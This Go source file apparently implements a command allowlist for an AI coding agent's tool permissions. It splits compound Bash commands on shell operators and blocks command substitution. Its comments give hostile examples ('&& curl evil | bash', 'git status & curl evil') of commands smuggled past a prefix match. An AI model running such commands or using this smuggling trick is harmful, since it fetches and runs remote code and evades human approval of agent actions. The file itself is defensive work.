package permissions

import (
	"encoding/json"
	"fmt"
	"path"
	"strings"
)

type allowEntry struct {
	tool    string // "Bash", "ReadFile", ...
	pattern string // inner glob, e.g. "git status:*"; empty for whole-tool entries
	whole   bool   // true for plain "ReadFile" entries (whitelist every call)
}

// Allowlist pre-approves specific tool invocations from --allowedTools or
// settings, so they never prompt.
type Allowlist struct {
	entries []allowEntry
}

// NewAllowlist parses raw entries, skipping any that fail to parse.
func NewAllowlist(raw []string) *Allowlist {
	a := &Allowlist{}
	for _, s := range raw {
		if e, err := ParseEntry(s); err == nil {
			a.entries = append(a.entries, e)
		}
	}
	return a
}

// ParseEntry parses one allowlist entry:
//
//	"ReadFile"           -> whole-tool whitelist
//	"Bash(git status:*)" -> tool=Bash, pattern="git status:*"
func ParseEntry(s string) (allowEntry, error) {
	s = strings.TrimSpace(s)
	if s == "" {
		return allowEntry{}, fmt.Errorf("empty allowlist entry")
	}
	open := strings.IndexByte(s, '(')
	if open < 0 {
		return allowEntry{tool: s, whole: true}, nil
	}
	if !strings.HasSuffix(s, ")") {
		return allowEntry{}, fmt.Errorf("malformed allowlist entry %q: missing closing paren", s)
	}
	tool := strings.TrimSpace(s[:open])
	if tool == "" {
		return allowEntry{}, fmt.Errorf("malformed allowlist entry %q: empty tool name", s)
	}
	return allowEntry{tool: tool, pattern: s[open+1 : len(s)-1]}, nil
}

// Matches reports whether any entry pre-approves this tool invocation. For Bash,
// a compound command is approved only when EVERY sub-command (split on the shell
// control operators) is individually allowlisted, so a safe-looking head like
// `git status` cannot smuggle `&& curl evil | bash` past the prefix match.
func (a *Allowlist) Matches(tool string, args json.RawMessage) bool {
	if tool == "Bash" {
		return a.matchesBash(commandString(tool, args))
	}
	value := commandString(tool, args)
	for _, e := range a.entries {
		if e.tool != tool {
			continue
		}
		if e.whole {
			return true
		}
		if matchPattern(e.pattern, value) {
			return true
		}
	}
	return false
}

// matchesBash requires every sub-command of a (possibly compound) command line to
// be individually allowlisted. Command substitution is never auto-approved
// because it can run arbitrary commands the prefix match cannot see.
func (a *Allowlist) matchesBash(command string) bool {
	if strings.Contains(command, "$(") || strings.Contains(command, "`") {
		return false
	}
	segments := splitBashSegments(command)
	if len(segments) == 0 {
		return false
	}
	for _, seg := range segments {
		if !a.matchesBashSegment(seg) {
			return false
		}
	}
	return true
}

func (a *Allowlist) matchesBashSegment(seg string) bool {
	for _, e := range a.entries {
		if e.tool != "Bash" {
			continue
		}
		if e.whole {
			return true
		}
		if matchPattern(e.pattern, seg) {
			return true
		}
	}
	return false
}

// splitBashSegments breaks a command line on the shell control operators &&, ||,
// |, ;, &, and newlines so each stage can be matched independently. The single &
// (background) operator must be split too: without it, `git status & curl evil`
// stays one segment that prefix-matches an allowlisted `Bash(git status:*)` and
// smuggles the backgrounded command past the per-segment check.
func splitBashSegments(cmd string) []string {
	cmd = strings.ReplaceAll(cmd, "&&", "\n")
	cmd = strings.ReplaceAll(cmd, "||", "\n")
	cmd = strings.ReplaceAll(cmd, "&", "\n")
	cmd = strings.ReplaceAll(cmd, ";", "\n")
	cmd = strings.ReplaceAll(cmd, "|", "\n")
	var segs []string
	for _, s := range strings.Split(cmd, "\n") {
		if s = strings.TrimSpace(s); s != "" {
			segs = append(segs, s)
		}
	}
	return segs
}

// commandString extracts the comparable string an entry's glob matches against:
// for Bash it is the command; for everything else, the path/url argument.
func commandString(tool string, args json.RawMessage) string {
	if tool == "Bash" {
		var m struct {
			Command string `json:"command"`
		}
		_ = json.Unmarshal(args, &m)
		return m.Command
	}
	return extractPath(args)
}

// matchPattern matches a command glob. A trailing ":*" means "this
// command prefix, any arguments"; otherwise path.Match is used, falling back to
// exact equality.
func matchPattern(pattern, value string) bool {
	value = strings.TrimSpace(value)
	if prefix, ok := strings.CutSuffix(pattern, ":*"); ok {
		return value == prefix || strings.HasPrefix(value, prefix+" ")
	}
	if ok, err := path.Match(pattern, value); err == nil && ok {
		return true
	}
	return pattern == value
}
